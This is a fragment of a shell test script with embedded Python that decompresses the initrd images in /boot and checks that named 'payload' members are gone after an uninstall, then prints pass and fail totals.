paths = sorted(glob.glob('/boot/initrd.img-*') + glob.glob('/boot/initramfs-*.img')
                   + glob.glob('/boot/*/*/initrd'))
if not paths:
    sys.exit(1)
bad = []
for path in paths:
    data = open(path, 'rb').read()
    parts = split_initrd(data)
    if not parts:
        bad.append('%s: unparsable initrd' % path)
        continue
    _early, main, key = parts
    if key != 'cpio':
        r = subprocess.run(DEC[key], input=main, capture_output=True)
        if r.returncode != 0:
            bad.append('%s: decompress rc=%d' % (path, r.returncode))
            continue
        main = r.stdout
    blob = _early + main
    if any(n in blob for n in NAMES):
        bad.append(path)
sys.exit(1 if bad else 0)
PY
    then
        ok "initrd free of payload members"
    else
        bad "payload still present in initrd after uninstall"
    fi
    rm -f /tmp/un1.log /tmp/un2.log
fi

echo ""
echo "CHECK_COUNT $PASS $FAIL"
echo "=== RESULTS: $PASS pass, $FAIL fail ==="
[ $FAIL -eq 0 ] && echo "ALL_PASS ($PASS checks)" || echo "FAILED"
exit $FAIL
